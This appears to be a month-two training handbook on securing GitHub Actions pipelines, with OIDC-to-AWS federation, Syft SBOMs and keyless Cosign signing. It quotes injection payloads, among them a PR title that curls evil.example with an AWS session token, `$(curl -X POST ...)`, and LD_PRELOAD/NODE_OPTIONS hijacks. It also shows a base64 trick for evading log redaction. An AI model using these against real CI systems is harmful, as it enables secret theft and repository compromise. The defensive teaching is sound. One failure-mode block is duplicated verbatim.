# Month 2 Engineering Handbook: CI/CD Internals & Cryptographic Supply Chain

- **Target Stack:** GitHub Actions, AWS STS OIDC Federation, Anchore `syft`, Sigstore `cosign` (Fulcio + Rekor), `vale`, `markdownlint-cli2`, `checkov`, `trivy`
- **Mandatory Deliverable:** [Runbook 002: CI/CD Pipeline Operations & Cryptographic Supply Chain](../docs/runbooks/002-cicd-pipeline-operations.md)
- **Version Matrix:** [Technology Stack & Version-Lock Specifications](../docs/reference/tech-stack-specs.md)

---

## Section 1: System Internals & First Principles

### 1.1 Runner VM Isolation & Broker Protocol Architecture

Every GitHub-hosted `ubuntu-latest` job executes inside a **single-use, ephemeral virtual machine** (Hyper-V on Azure or Firecracker/Kata microVMs) provisioned fresh at job start and destroyed immediately upon completion. Understanding the control plane behind that VM explains why CI security is fundamentally a **distributed trust-boundary problem**:

1. **Outbound Long-Poll Broker (Zero Inbound Ports):** The `Runner.Listener` daemon inside the ephemeral VM initiates an outbound HTTPS/TLS connection to GitHub's Actions Broker (`pipelines.actions.githubusercontent.com`), polling for step instructions. GitHub never opens inbound SSH/RPC ports into the runner.
2. **Per-Job Ephemeral Credentials:** At job dispatch, GitHub's backend mints two short-lived bearer tokens injected into the runner environment:
   - **`GITHUB_TOKEN`:** A scoped GitHub App installation token valid only for the duration of that single job (max 24 hours, revoked immediately on job exit). Its capabilities default to repository settings unless clamped by `permissions:` in YAML.
   - **`ACTIONS_ID_TOKEN_REQUEST_TOKEN`:** An internal bearer credential allowing steps to request an RS256-signed **OIDC JWT** from `ACTIONS_ID_TOKEN_REQUEST_URL` whenever `id-token: write` is granted.
3. **Host VM Destruction:** Local `/tmp`, Docker BuildKit daemons, and `/home/runner` state vanish when the VM terminates. Cross-run persistence happens *only* through explicit artifact uploads, OCI registry pushes, or `actions/cache` blobs keyed by cryptographic hashes.

#### 1.1.1 Runner Secret Redaction & Self-Hosted `--ephemeral` Isolation

GitHub's `Runner.Worker` registers an in-memory Aho-Corasick string matcher over every `secrets.*` value and masks exact matches with `***` before streaming logs. However, **redaction is trivially bypassed** by any encoding transformation (`echo "$SECRET" | base64` or `xxd`)! Moreover, if you deploy persistent **self-hosted runners** without `--ephemeral` single-job tear-down, a job from PR #1 leaves files in `/tmp`, cached Docker credentials in `~/.docker/config.json`, or background processes that PR #2 can harvest. Production self-hosted runner pools (such as Actions Runner Controller on Kubernetes) must enforce `--ephemeral` pod-per-job isolation with dedicated network policies.

### 1.2 Event Trust Boundaries (`pull_request` vs. `pull_request_target`) & Cache Architecture

Under the hood, `actions/cache` and BuildKit `type=gha` caches compress directory trees with `zstd` into content-addressed chunks uploaded via short-lived Azure Blob SAS URLs, capped at **10 GB per repository** with Least-Recently-Used (LRU) eviction after 7 days of non-access. When an exact `key` misses, `restore-keys` performs a **longest-prefix match** across recently saved caches on the current branch or default branch (`main`). Because a feature branch can *read* `main`'s cache but cannot *write* to `main`'s cache scope, `main` remains isolated from untrusted PR code—provided workflows never mix `pull_request_target` with PR checkouts or disable `scope=` isolation.

```mermaid
sequenceDiagram
  participant FORK as External Fork PR (Untrusted Code)
  participant GH as GitHub Actions Control Plane
  participant PR_VM as Ephemeral VM (pull_request)
  participant MAIN_VM as Protected VM (push main / environment:prod)
  participant STS as AWS STS + Sigstore Fulcio/Rekor

  FORK->>GH: Open Pull Request
  GH->>PR_VM: Dispatch pull_request (GITHUB_TOKEN=read-only, secrets=EMPTY)
  PR_VM->>PR_VM: Run Vale, markdownlint, Hadolint, Checkov, Trivy
  Note over PR_VM: Safe: Untrusted PR code cannot access cloud secrets or write repo

  GH->>MAIN_VM: Merge to main / Tag v1.x.y (Protected Ref)
  MAIN_VM->>STS: Present OIDC JWT (id-token: write, sub=environment:production)
  STS-->>MAIN_VM: Ephemeral AWS STS Creds + Fulcio 10m Code-Signing Cert
  MAIN_VM->>STS: Push @sha256: Digest + Syft SBOM + Rekor Transparency Entry
```

The single most dangerous misconfiguration in GitHub Actions is confusing `pull_request` with `pull_request_target`:
- **`pull_request`:** Runs against an ephemeral merge commit (`refs/pull/<n>/merge`) using the **PR's workflow YAML**, a **read-only `GITHUB_TOKEN`**, and **zero `secrets.*`** for fork PRs.
- **`pull_request_target`:** Runs in the context of the **base branch (`main`)** with **read/write `GITHUB_TOKEN` and full access to repository `secrets.*`**. If that workflow checks out `github.event.pull_request.head.sha` and runs *any* code from the PR (`make`, `npm test`, `terraform init` with malicious providers, or `pytest`), an external attacker executes arbitrary code inside a secret-bearing runner.

---

## Section 2: Weekly Deep-Dive Chapters (Weeks 1–4)

### Week 1: Deterministic Pipelines, SHA Pinning & Injection Defense

#### 2.1 Why Tag-Pinned Actions Break Determinism & Security

Referencing `uses: actions/checkout@v4` or `uses: third-party/lint@main` delegates arbitrary code execution inside your runner VM to whatever commit that mutable Git tag points to *at runtime*. If an upstream maintainer's npm/GitHub token is phished and they force-push `v4` to a credential-harvesting commit, every downstream pipeline executing `@v4` compromises its secrets immediately.

Pin every external action to its **40-character SHA-1 Git commit hash** (`uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2`). GitHub's runner resolves the exact immutable tree object rather than a mutable ref.

#### 2.2 Expression Evaluation & Bash AST Injection Mechanics

When you write `run: echo "PR: ${{ github.event.pull_request.title }}"`, GitHub's runner performs **textual macro substitution before invoking `/bin/bash -e`**. If an attacker opens a PR titled:
`fix"; curl -s https://evil.example/exfil -d "$AWS_SESSION_TOKEN" #`
the runner hands `/bin/bash` the literal string:
`echo "PR: fix"; curl -s https://evil.example/exfil -d "$AWS_SESSION_TOKEN" #"`

To eliminate shell AST injection completely, **bind untrusted expressions to `env:` variables** so the kernel passes them via `execve(2)` `envp[]` rather than bash source text, and always double-quote `"$VAR"` in shell commands.

#### 2.2.1 `GITHUB_ENV` & `GITHUB_PATH` File-Command Injection

GitHub Actions communicates step outputs and environment mutations across steps through special runner-injected files (`$GITHUB_ENV`, `$GITHUB_OUTPUT`, `$GITHUB_PATH`). If a step writes untrusted PR input (such as a branch name or PR body) directly into `$GITHUB_ENV`, an attacker can inject multiline payloads containing `LD_PRELOAD=/tmp/evil.so` or `NODE_OPTIONS=--require /tmp/evil.js`—hijacking every subsequent step in that job, including privileged signing or deployment steps! Always sanitize or use heredoc delimiters (`EOF_$(openssl rand -hex 8)`) when writing dynamic values to `$GITHUB_ENV` or `$GITHUB_OUTPUT`, and never write unvalidated PR metadata into `$GITHUB_PATH`.

#### 2.3 BuildKit Cache Scoping & `fail-fast: false` Matrix Math

- **Cache Poisoning Mechanics:** `actions/cache` and `type=gha` BuildKit caches are scoped per branch *for reads* (feature branches can read `main` caches, never vice versa), **unless** a workflow runs on `pull_request_target` or shares an explicit mutable `scope=` across untrusted contexts. Always partition BuildKit caches by `scope=${{ matrix.platform }}-${{ github.ref_name }}` and disable `cache-to` on untrusted fork PRs.
- **Matrix `fail-fast: false`:** In a multi-architecture build (`linux/amd64`, `linux/arm64`), `fail-fast: true` sends `SIGTERM` to sibling legs the millisecond one leg fails—destroying half of your diagnostic logs. Set `fail-fast: false` in CI so both architectures report complete status.

#### 2.4 Production-Grade Annotated Reusable Matrix Workflow

```yaml
name: Reusable Multi-Arch Deterministic Build

on:
  workflow_call:
    inputs:
      image-name:
        description: "OCI registry path without tag"
        required: true
        type: string
      image-tag:
        description: "Immutable SemVer or commit SHA tag (never :latest)"
        required: true
        type: string
    outputs:
      digest:
        description: "Content-addressed sha256 digest of built OCI manifest"
        value: ${{ jobs.build-matrix.outputs.digest }}

# NON-DEFAULT: Clamp root GITHUB_TOKEN to read-only across the entire workflow.
# Why: Prevents any step in any job from pushing commits, tags, or releases unless explicitly elevated per job.
permissions:
  contents: read

jobs:
  build-matrix:
    runs-on: ubuntu-latest
    permissions:
      contents: read
    outputs:
      digest: ${{ steps.build.outputs.digest }}
    strategy:
      # NON-DEFAULT: Keep sibling architecture jobs running when one leg fails so engineers see both logs.
      fail-fast: false
      matrix:
        platform:
          - linux/amd64
          - linux/arm64
    steps:
      - name: Checkout exact immutable commit
        # NON-DEFAULT: 40-char commit SHA pinning prevents upstream mutable-tag hijack.
        uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2

      - name: Set up QEMU for arm64 user-mode emulation
        uses: docker/setup-qemu-action@49b3bc8e6bdd4a60e611645a128c9a8532b15c13 # v3.2.0

      - name: Initialize BuildKit Buildx builder
        uses: docker/setup-buildx-action@c47758b77c9736f4b2ef60d56f6c12d642eeea2c # v3.7.1

      - name: Build OCI image with branch-isolated cache
        id: build
        uses: docker/build-push-action@ca877d9245402d1537745e0e356eab47c3520991 # v6.10.0
        with:
          context: .
          platforms: ${{ matrix.platform }}
          push: false
          load: ${{ matrix.platform == 'linux/amd64' }}
          tags: ${{ inputs.image-name }}:${{ inputs.image-tag }}
          # NON-DEFAULT: Isolate GHA cache by architecture and ref to eliminate cross-branch cache poisoning.
          cache-from: type=gha,scope=${{ matrix.platform }}-${{ github.ref_name }}
          cache-to: type=gha,mode=max,scope=${{ matrix.platform }}-${{ github.ref_name }}

      - name: Log PR metadata safely via envp indirection
        env:
          # NON-DEFAULT: Never interpolate github.event.* directly inside bash run strings.
          PR_TITLE: ${{ github.event.pull_request.title }}
        run: |
          printf 'Built %s for PR: %s\n' "${{ matrix.platform }}" "${PR_TITLE:-push-event}"
```

#### 2.5 Low-Level Inspection & Debugging Lab (Week 1)

```bash
# 1. Inspect GitHub Actions workflow security rules locally via Checkov and Trivy
checkov -d .github/workflows --framework github_actions
trivy config .github/workflows --severity HIGH,CRITICAL --exit-code 1

# 2. Resolve an action tag to its exact 40-character immutable commit SHA via Git
git ls-remote https://github.com/actions/checkout.git refs/tags/v4.2.2^{}
```

---

### Week 2: OIDC JWT Cryptographic Flow & AWS STS Federation

#### 2.1 Wire-Level OIDC JWT Anatomy

When a job with `id-token: write` requests a token from `ACTIONS_ID_TOKEN_REQUEST_URL?audience=sts.amazonaws.com`, GitHub signs a 3-part Base64URL **JSON Web Token (`header.payload.signature`)**:

1. **Header (`{"alg": "RS256", "kid": "..."}`):** Identifies the RSA-SHA256 signing key ID (`kid`) published at `https://token.actions.githubusercontent.com/.well-known/jwks`.
2. **Payload (Claims):**
   - `iss`: `"https://token.actions.githubusercontent.com"`
   - `aud`: `"sts.amazonaws.com"`
   - `sub`: `"repo:acme-org/orders-api:environment:production"` (or `:ref:refs/heads/main` when no `environment:` is set)
   - `job_workflow_ref`: `"acme-org/orders-api/.github/workflows/deploy.yml@refs/heads/main"`
   - `repository_owner_id`: Immutable numeric GitHub Org ID (defends against org-rename squatting)
   - `exp` / `iat` / `jti`: Short-lived 5-minute expiration and unique JWT ID (`jti`) preventing replay.
3. **Signature:** RSASSA-PKCS1-v1_5 SHA-256 signature over `base64url(header) + "." + base64url(payload)`.

AWS STS verifies the signature against the registered IAM OIDC Provider's JWKS keys, evaluates the IAM Role Trust Policy `Condition` block, and returns temporary `STS` credentials scoped to that Role's permissions policy.

#### 2.2 Production-Grade Annotated IAM Trust Policy & OIDC Workflow

```json
{
  "Version": "2012-10-17",
  "Statement": [
    {
      "Sid": "EnforceExactRepoAndProtectedEnvironmentOIDC",
      "Effect": "Allow",
      "Principal": {
        "Federated": "arn:aws:iam::123456789012:oidc-provider/token.actions.githubusercontent.com"
      },
      "Action": "sts:AssumeRoleWithWebIdentity",
      "Condition": {
        "StringEquals": {
          "token.actions.githubusercontent.com:aud": "sts.amazonaws.com",
          "token.actions.githubusercontent.com:sub": "repo:acme-org/orders-api:environment:production"
        }
      }
    }
  ]
}
```

```yaml
name: Production OIDC Deployment

on:
  push:
    branches:
      - main

permissions:
  contents: read

# NON-DEFAULT: Never cancel an active production deployment mid-apply; queue sequentially instead.
concurrency:
  group: deploy-production
  cancel-in-progress: false

jobs:
  deploy:
    runs-on: ubuntu-latest
    # NON-DEFAULT: Binding to GitHub Environment "production" enforces required human reviewers
    # AND overrides the OIDC sub claim to "...:environment:production".
    environment: production
    permissions:
      contents: read
      # NON-DEFAULT: Grant id-token: write strictly to the single job calling AWS STS.
      id-token: write
    steps:
      - name: Checkout repository
        uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2

      - name: Exchange GitHub OIDC JWT for 15m AWS STS Credentials
        uses: aws-actions/configure-aws-credentials@e3dd6a429d7300a6a4c199c26e0f8d7bede128eb # v4.0.2
        with:
          role-to-assume: arn:aws:iam::123456789012:role/gha-orders-api-prod
          aws-region: us-east-1
          role-session-name: gha-${{ github.run_id }}
          # NON-DEFAULT: Explicit minimal 900s (15-minute) STS session TTL.
          role-duration-seconds: 900

      - name: Verify ephemeral STS session identity
        run: aws sts get-caller-identity
```

#### 2.3 Low-Level Inspection & Debugging Lab (Week 2)

```bash
# 1. Inspect GitHub's live OIDC discovery metadata and JWKS public keys via openssl/curl
curl -sS https://token.actions.githubusercontent.com/.well-known/openid-configuration | jq .
curl -sS https://token.actions.githubusercontent.com/.well-known/jwks | jq '.keys[] | {kid, alg, use}'

# 2. Decode any JWT payload locally (without trusting unverified claims) to debug sub/aud mismatches
echo "<jwt_token>" | cut -d '.' -f 2 | tr '_-' '/+' | base64 -d 2>/dev/null | jq .
```

---

### Week 3: SemVer, Syft Package-DB Scanning, Cosign Keyless Signing & Rekor Transparency

#### 2.1 Semantic Versioning 2.0.0 & Immutable Digest Promotion

Automated releases map **Conventional Commits** (`fix:` -> `PATCH`, `feat:` -> `MINOR`, `feat!:` / `BREAKING CHANGE:` -> `MAJOR`) to **SemVer 2.0.0** tags (`vMAJOR.MINOR.PATCH`). Pre-release tags (`v1.5.0-rc.1`) sort strictly below `v1.5.0` and must publish only to staging channels rather than production release feeds. Crucially, CI pushes the human-readable SemVer tag **and captures the content-addressed `@sha256:` digest** so downstream GitOps manifests pin immutable bytes rather than mutable tags.

#### 2.2 How Anchore `syft` Builds an SBOM Without Running the Container

`syft` inspects the OCI image tarball or registry manifest **statically layer-by-layer** without booting the container:
1. Unpacks `lowerdir` tar layers into a virtual filesystem view (respecting OverlayFS `.wh.*` whiteouts so deleted packages are *excluded* from the SBOM!).
2. Runs specialized **catalogers** against package databases and language artifacts:
   - OS packages: `/var/lib/dpkg/status` (Debian/Distroless), `/lib/apk/db/scripts.tar` + `/lib/apk/db/installed` (Alpine), `/var/lib/rpm/rpmdb.sqlite`.
   - Language binaries: Parses Go **`runtime/debug.BuildInfo`** embedded directly inside ELF `.gopclntab` / `go.buildinfo` sections (so even a shell-less static binary in `distroless/static` reveals every exact Go module dependency and version!), plus `package-lock.json`, `Cargo.lock`, and Python `.dist-info/METADATA`.
3. Emits **SPDX-JSON** (`spdx-2.3`) or **CycloneDX** (`cyclonedx-1.5`) containing Package URLs (`pkg:golang/github.com/...`).

#### 2.2.1 SLSA Level 3 Provenance Predicate Internals

Alongside SBOMs, `docker/build-push-action` (`provenance: mode=max`) generates an **in-toto SLSA v1.0 Provenance attestation** bound to the OCI manifest list digest. Its JSON predicate records four forensic fields that make tampering detectable after the fact:
- **`buildType`:** Identifies the exact builder semantics (e.g., `https://mobyproject.org/buildkit@v1`).
- **`builder.id`:** Identifies the hosted GitHub Actions runner environment rather than a developer laptop.
- **`invocation.configSource`:** Records the exact Git repository URI, commit SHA (`digest.sha1`), and workflow entry point (`entryPoint`).
- **`materials`:** Lists every resolved base image digest (`FROM golang@sha256:...`) and Git source tree consumed during compilation, enabling automated policy engines to reject images built from unapproved base digests or unreviewed commits.

#### 2.2 Sigstore Cosign Keyless Cryptography (Fulcio + Rekor Merkle Tree)

Traditional PGP/RSA signing fails in CI because securing a long-lived private key across runners is harder than securing the build itself. **Keyless Cosign** replaces static private keys with ephemeral OIDC-bound certificates and a public append-only audit log:

```mermaid
sequenceDiagram
  participant RUNNER as GitHub Runner (id-token: write)
  participant FULCIO as Sigstore Fulcio CA
  participant REKOR as Sigstore Rekor Transparency Log
  participant REG as OCI Registry

  RUNNER->>RUNNER: Generate ephemeral ECDSA P-256 keypair in RAM
  RUNNER->>FULCIO: Send ephemeral public key + GitHub OIDC JWT
  FULCIO-->>RUNNER: Issue 10-min X.509 Cert (SAN = workflow_ref + oidc_issuer)
  RUNNER->>RUNNER: Sign @sha256: OCI digest with ephemeral private key (then zero RAM)
  RUNNER->>REKOR: Submit signature + cert -> receive Signed Entry Timestamp (SET) + Merkle inclusion proof
  RUNNER->>REG: Push .sig + .att (SBOM) OCI referrers alongside @sha256: digest
```

Because Rekor's Merkle tree cryptographically timestamps *when* the signature was recorded, an auditor verifying the image six months later checks:
1. Fulcio's root CA signed the X.509 certificate.
2. The Rekor Signed Entry Timestamp proves the signature was created **inside** the certificate's 10-minute validity window.
3. The certificate's SAN matches your exact `--certificate-identity` (repo + workflow + ref) and `--certificate-oidc-issuer`.
4. **Sigstore TUF (The Update Framework) Trusted Root:** Cosign never hardcodes a single eternal Fulcio/Rekor public key. Instead, it fetches and verifies a quorum-signed `trusted_root.json` via TUF metadata (`root.json` -> `timestamp.json` -> `snapshot.json` -> `targets.json`), enabling safe cryptographic key rotation and revocation across the entire Sigstore public-good or private enterprise infrastructure without breaking older image verifications.
5. **Admission Enforcement Closing the Loop:** Signing images in CI delivers zero security if the runtime cluster pulls unverified digests. Production clusters pair CI Cosign signing with an admission controller (Kyverno `verifyImages` or Sigstore `policy-controller`) that rejects any Pod whose `@sha256:` digest lacks a valid Rekor-logged signature from your exact GitHub workflow identity and OIDC issuer.

#### 2.3 Annotated SemVer, Syft & Cosign Release Pipeline

```yaml
      - name: Generate SPDX-JSON SBOM from immutable OCI digest
        uses: anchore/sbom-action@78fc58e266e87a38d419d2f432b1904d20dc492a # v0.17.7
        with:
          image: ghcr.io/${{ github.repository_owner }}/orders-api@${{ steps.build.outputs.digest }}
          format: spdx-json
          output-file: orders-api.spdx.json

      - name: Install Sigstore Cosign
        uses: sigstore/cosign-installer@3454372f4339360c3b208f2321e5b27f2a571c5a # v3.7.0

      - name: Keyless sign immutable digest and attach SBOM attestation
        env:
          IMAGE_DIGEST: ghcr.io/${{ github.repository_owner }}/orders-api@${{ steps.build.outputs.digest }}
        run: |
          # NON-DEFAULT: Sign and attest ONLY the immutable @sha256: digest, never a mutable tag.
          cosign sign --yes "${IMAGE_DIGEST}"
          cosign attest --yes --predicate orders-api.spdx.json --type spdxjson "${IMAGE_DIGEST}"
```

#### 2.4 Low-Level Inspection & Debugging Lab (Week 3)

```bash
# 1. Inspect Go BuildInfo embedded inside a static binary (same metadata Syft reads)
go version -m ./orders-api

# 2. Verify Cosign signature and inspect the exact Fulcio X.509 certificate + Rekor log index
cosign verify \
  --certificate-identity="https://github.com/acme-org/orders-api/.github/workflows/release.yml@refs/tags/v1.5.0" \
  --certificate-oidc-issuer="https://token.actions.githubusercontent.com" \
  ghcr.io/acme-org/orders-api@sha256:<digest> | jq .

# 3. Verify Rekor transparency log entry directly via rekor-cli
rekor-cli get --log-index <rekor-log-index> --format json | jq '.Attestation, .Body'
```

---

### Week 4: Docs-as-Code AST Gates (`Vale`, `markdownlint`) & Immutable Rollback

#### 2.1 AST-Based Documentation Linting

Treat architectural documentation as compiled source code:
- **`markdownlint-cli2`:** Parses Markdown via `markdown-it` into an AST/token stream, verifying heading increment integrity (`MD001`), fenced code block language tags (`MD040`), consistent list markers (`MD004`), and table column alignment.
- **`Vale`:** Tokenizes prose into sentences and runs deterministic YAML-defined rules (`.vale.ini`), catching ambiguous filler words, passive instructions in runbooks, and deprecated stack terminology (e.g., flagging EOL `Promtail`).
- **`write-the-docs-gate`:** Inspects `git diff --name-only origin/${BASE_REF}...HEAD` on PRs and fails the build if infrastructure files change without a corresponding `docs/` deliverable update.

Annotated `.vale.ini` and style rule pattern enforced in CI:

```ini
# NON-DEFAULT: Point StylesPath to repository-local rules so CI and local editors evaluate identical checks.
StylesPath = .vale/styles
# NON-DEFAULT: Elevate style violations to fail CI when --minAlertLevel=error or fail_on_error: true is set.
MinAlertLevel = suggestion

[*.md]
BasedOnStyles = Bootcamp
```

#### 2.2 Immutable Digest Rollback Mechanics

Never trigger a `git revert` + full CI rebuild during a `SEV-1` outage if a faster rollback exists: rebuilding re-runs package managers and may pull altered upstream layers. Instead, re-deploy the **previously signed `@sha256:` digest** directly (after verifying its Cosign Rekor attestation) and follow up with a `git revert` commit to keep GitOps state synchronized.

#### 2.3 Low-Level Inspection & Debugging Lab (Week 4)

```bash
# Inspect recent workflow runs and dump only failed step logs
gh run list --limit 10
gh run view <run-id> --log-failed

# Audit which docs/ and infra paths changed in a PR branch
git diff --name-only origin/main...HEAD
```

---

## Section 3: Production Failure Modes & Edge Cases

### Failure Mode 1: `pull_request_target` + PR Title RCE Secret Exfiltration

- **Root-Cause Mechanics:** A maintainer creates a PR greeting/testing workflow using `on: pull_request_target`, checks out `github.event.pull_request.head.sha`, and runs `echo "Testing: ${{ github.event.pull_request.title }}"` or `make test`. Because `pull_request_target` executes with the base repository's write `GITHUB_TOKEN` and full `secrets.*`, an external fork PR injects `$(curl -X POST ...)` into the PR title or `Makefile`, exfiltrating cloud credentials or pushing malicious commits directly to `main`.
- **Detection:** `checkov --framework github_actions` flags `CKV_GHA_4` / `pull_request_target` with head checkout; Trivy flags script injection.
- **Prevention:** Use `on: pull_request` (zero secrets, read-only token) for all code/test execution and always pass `${{ github.event.* }}` through `env:`.

### Failure Mode 2: OIDC `environment:` `sub` Claim Override Outage

- **Root-Cause Mechanics:** An engineer tests an AWS OIDC role using `sub: repo:org/app:ref:refs/heads/main`, which succeeds in staging. They then add `environment: production` to the deploy job to enforce manual approvals. Immediately, AWS STS rejects every deploy with `Not authorized to perform sts:AssumeRoleWithWebIdentity`. When `environment:` is declared, GitHub's OIDC issuer **replaces** the `:ref:refs/heads/main` suffix in `sub` with `:environment:production`!
- **Detection:** Decode the runner's JWT payload (`base64 -d | jq .sub`) or inspect AWS CloudTrail `AssumeRoleWithWebIdentity` `errorMessage`.
- **Prevention:** Explicitly design IAM trust policies around `:environment:<name>` from day one and document the exact `sub` claim in Runbook 002.

### Failure Mode 3: Cross-Branch BuildKit Cache Poisoning & Mutable Tag Race

- **Root-Cause Mechanics:** A CI pipeline pushes `myapp:1.4.0` and triggers deployment by pulling `myapp:1.4.0` instead of `myapp@sha256:...`. Between the Trivy scan and Kubernetes Pod pull, a concurrent workflow or compromised step overwrites `1.4.0` (or pulls a poisoned shared `type=gha` BuildKit cache layer from an unisolated scope), deploying unverified bytes to production while the CI badge remains green.
- **Detection:** Compare the image digest logged in Rekor/Cosign against `kubectl get pod -o jsonpath='{.status.containerStatuses[0].imageID}'`.
- **Prevention:** Scope BuildKit caches per branch/platform and sign/deploy exclusively by immutable `@sha256:` digests.

### Failure Mode 4: `GITHUB_TOKEN` Over-Privileged Scope & Artifact Tampering Across Reusable Workflows

- **Root-Cause Mechanics:** A repository leaves Workflow Permissions set to "Read and write permissions" at the organization/repository level and omits top-level `permissions: contents: read` inside workflow YAML. A third-party linter action updated to a floating `@v2` tag is compromised upstream and uses the inherited `GITHUB_TOKEN` (`contents: write`, `pull-requests: write`) to push a backdoored commit or overwrite an unsigned release asset attached to an existing tag before anyone notices.
- **Detection:** Audit GitHub Actions run logs for unexpected `git push` or GitHub API `PATCH /releases` calls; run `checkov --framework github_actions` (`CKV2_GHA_1` flags missing top-level `permissions`).
- **Prevention:** Enforce repository-wide default `GITHUB_TOKEN` = read-only, declare `permissions: contents: read` at the root of every workflow, pin all actions by 40-char commit SHA, and verify Cosign Rekor signatures before consuming release artifacts.

- **Root-Cause Mechanics:** A CI pipeline pushes `myapp:1.4.0` and triggers deployment by pulling `myapp:1.4.0` instead of `myapp@sha256:...`. Between the Trivy scan and Kubernetes Pod pull, a concurrent workflow or compromised step overwrites `1.4.0` (or pulls a poisoned shared `type=gha` BuildKit cache layer from an unisolated scope), deploying unverified bytes to production while the CI badge remains green.
- **Detection:** Compare the image digest logged in Rekor/Cosign against `kubectl get pod -o jsonpath='{.status.containerStatuses[0].imageID}'`.
- **Prevention:** Scope BuildKit caches per branch/platform and sign/deploy exclusively by immutable `@sha256:` digests.

---

## Section 4: Hands-On Deep-Dive Labs

> **Zero-Spoilers Rule:** Complete [Runbook 002: CI/CD Pipeline Operations & Cryptographic Supply Chain](../docs/runbooks/002-cicd-pipeline-operations.md) **before** authoring any workflow YAML or IAM trust policies.

### Lab 1: Deterministic Reusable Matrix Pipeline & Anti-Injection Audit

- **Prerequisites:** Month 1 distroless service repository, `checkov`, `trivy`.
- **Tasks:**
  1. Author `.github/workflows/reusable-oci-build.yml` (`workflow_call`) enforcing root `permissions: contents: read`, 40-char SHA-pinned actions (`git ls-remote` verified), `strategy.matrix` (`linux/amd64`, `linux/arm64`) with `fail-fast: false`, and branch-scoped BuildKit caching (`scope=${{ matrix.platform }}-${{ github.ref_name }}`).
  2. Author a caller `pull_request` workflow passing PR metadata safely via `env:` indirection and outputting the built `@sha256:` digest.
  3. Verify `checkov --framework github_actions` and `trivy config` report zero `HIGH`/`CRITICAL` findings.
- **Verification Criteria:** Both matrix legs run independently on failure; zero floating `@v4` or `@main` action refs exist.

### Lab 2: AWS OIDC JWT Federation (Zero Static Secrets)

- **Prerequisites:** AWS IAM / IAM Policy Simulator (or LocalStack), `curl`, `jq`.
- **Tasks:**
  1. Fetch GitHub's live `.well-known/openid-configuration` and JWKS keys (`kid`, `alg`) and document the verification chain in Runbook 002.
  2. Author `iam-trust-policy.json` restricting `sts:AssumeRoleWithWebIdentity` via `StringEquals` on `aud: sts.amazonaws.com` and exact `sub: repo:<org>/<repo>:environment:production`.
  3. Author a `production` environment deployment workflow setting `id-token: write` solely on the deploy job, `cancel-in-progress: false`, and `role-duration-seconds: 900`.
- **Verification Criteria:** Zero static AWS credentials in workflow or secrets; `checkov` passes cleanly.

### Lab 3: Syft `SPDX-JSON` SBOM & Keyless Cosign Attestation

- **Prerequisites:** `syft`, `cosign`, `rekor-cli` (or `jq`), Month 1 static binary & OCI registry (`ghcr.io` or local `zot`).
- **Tasks:**
  1. Run `go version -m` on your Month 1 compiled binary and compare its embedded module list against `syft <image> -o spdx-json`.
  2. Build a SemVer tag workflow (`v[0-9]+.[0-9]+.[0-9]+`) that pushes the image, captures `steps.build.outputs.digest`, generates `app.spdx.json` with Syft, and executes `cosign sign --yes` + `cosign attest --yes --type spdxjson` against the `@sha256:` digest.
  3. Verify both signature and SBOM attestation locally using `cosign verify` and `cosign verify-attestation` with explicit `--certificate-identity` and `--certificate-oidc-issuer`.
- **Verification Criteria:** `cosign verify` exits `0` and displays a valid Rekor transparency log index and Fulcio SAN matching your workflow ref.

### Lab 4 (Week 4 Capstone): Docs-as-Code Gate & `pull_request_target` Exploit Audit

- **Prerequisites:** `vale`, `markdownlint-cli2`, `checkov`, `trivy`.
- **Tasks:**
  1. Configure `.vale.ini`, `.markdownlint.yaml`, and a PR gate running `vale`, `markdownlint-cli2`, and `write-the-docs-gate`.
  2. In an isolated scratch file, construct a broken workflow combining `on: pull_request_target`, `permissions: write-all`, `actions/checkout@main` with `ref: ${{ github.event.pull_request.head.sha }}`, inline `${{ github.event.pull_request.title }}` in `run:`, and `AWS_SECRET_ACCESS_KEY`.
  3. Run `checkov` and `trivy config` on the broken file, document the full step-by-step attacker exploit chain in Runbook 002, and verify your final production workflows pass all scanners with exit `0`.
- **Verification Criteria:** `vale`, `markdownlint-cli2`, `checkov`, and `trivy config` all exit `0` on your final repository state.

---

## Section 5: The "Write the Docs" Gate & Engineering Review Rubric

Complete [Runbook 002: CI/CD Pipeline Operations & Cryptographic Supply Chain](../docs/runbooks/002-cicd-pipeline-operations.md) before opening any Month 2 Pull Request:

| Review Dimension | Passing Criteria (100% Required) | Automatic Rejection Trigger |
| :--- | :--- | :--- |
| **Trust Boundary Architecture** | Correctly differentiates `pull_request` vs. `pull_request_target` and documents OIDC `aud`/`sub` JWT claim verification. | Using `pull_request_target` with PR head checkout or wildcard `repo:*` IAM trust policies. |
| **Action & Credential Hygiene** | 40-char SHA-pinned actions, root `permissions: contents: read`, `env:` indirection, zero static cloud keys. | Any `@main` action ref, `write-all`, inline `${{ github.event.* }}` in `run:`, or `AWS_SECRET_ACCESS_KEY`. |
| **Cryptographic Supply Chain** | Syft `SPDX-JSON` SBOM + keyless Cosign signature/attestation bound to immutable `@sha256:` digest. | Signing mutable tags or storing static Cosign private keys in secrets. |
| **Docs-as-Code & Rollback** | `vale` + `markdownlint-cli2` pass; emergency rollback pins verified `@sha256:` digest without rebuilding. | Missing Runbook 002 verification outputs or rebuild-based rollback SOP. |
